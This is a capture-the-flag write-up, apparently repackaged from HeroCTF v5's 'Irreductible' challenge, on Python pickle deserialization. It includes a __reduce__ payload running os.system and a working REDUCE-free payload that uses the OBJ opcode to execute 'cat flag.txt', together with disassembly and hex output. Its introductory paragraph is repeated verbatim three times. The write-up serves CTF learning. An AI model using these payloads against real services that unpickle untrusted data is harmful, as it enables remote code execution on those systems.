# Irreductible

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1387337B61F59B8C`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Misc/Irreductible/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Misc/Irreductible/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

A Python deserialization challenge ? Easy ! I'll just copy-paste a generic payload and ... oh, *oh no*. Format : <REDACTED_FLAG> Author : yarienkiva

## Concept

A Python deserialization challenge ? Easy ! I'll just copy-paste a generic payload and ... oh, *oh no*. Format : <REDACTED_FLAG> Author : yarienkiva

## Objective

Reproduce the documented solution for Irreductible and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)
- Write up (command 3)

## Tools

python

## Phases

### analysis: Write up

This write-up is a TL;DR version of a blogpost I published a while ago, feel free to check it out for a more thorough write-up. Pretty much all the payloads online use the REDUCE instruction. An example : The challenge however requires a payload that *doesn't* contain a REDUCE so the only option is to search for other exploit primitives similar to REDUCE in the pickle source code. This search yields an interesting function: _instantiate. Two different instructions that use the _instantiate funct

```py
from pickletools import optimize, dis
import pickle
import os

class RCE:
    def __reduce__(self):
        return os.system, ('touch /tmp/pwned',)

dis(optimize(pickle.dumps(RCE())))
"""
    0: \x80 PROTO      4
    2: \x95 FRAME      37
   11: \x8c SHORT_BINUNICODE 'posix'
   18: \x8c SHORT_BINUNICODE 'system'
   26: \x93 STACK_GLOBAL                        # 1. push posix.system
   27: \x8c SHORT_BINUNICODE 'touch /tmp/pwned'
   45: \x85 TUPLE1                              # 2. push ('touch /tmp/pwned',)
   46: R    REDUCE                              # 3. args = stack.pop()
                                                #    func = stack[-1]
                                                #    call func(*args)
   47: .    STOP
highest protocol among opcodes = 4
"""
```

### analysis: Write up (command 2)

This write-up is a TL;DR version of a blogpost I published a while ago, feel free to check it out for a more thorough write-up. Pretty much all the payloads online use the REDUCE instruction. An example : The challenge however requires a payload that *doesn't* contain a REDUCE so the only option is to search for other exploit primitives similar to REDUCE in the pickle source code. This search yields an interesting function: _instantiate. Two different instructions that use the _instantiate funct

```py
def _instantiate(self, klass, args):
    # [...] 
    value = klass(*args)
    # [...]
    self.append(value) # push value onto the stack
```

### analysis: Write up (command 3)

This write-up is a TL;DR version of a blogpost I published a while ago, feel free to check it out for a more thorough write-up. Pretty much all the payloads online use the REDUCE instruction. An example : The challenge however requires a payload that *doesn't* contain a REDUCE so the only option is to search for other exploit primitives similar to REDUCE in the pickle source code. This search yields an interesting function: _instantiate. Two different instructions that use the _instantiate funct

```py
>>> payload_obj
b'(cos\nsystem\nS"cat flag.txt"\no.'

>>> pickletools.dis(payload_obj)
    0: (    MARK
    1: c        GLOBAL     'os system'
   12: S        STRING     'cat flag.txt'
   28: o        OBJ        (MARK at 0)
   29: .    STOP

# 🥒 : 28636f730a73797374656d0a532263617420666c61672e747874220a6f2e
# <REDACTED_FLAG>
```

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Misc/Irreductible/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Misc/Irreductible/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
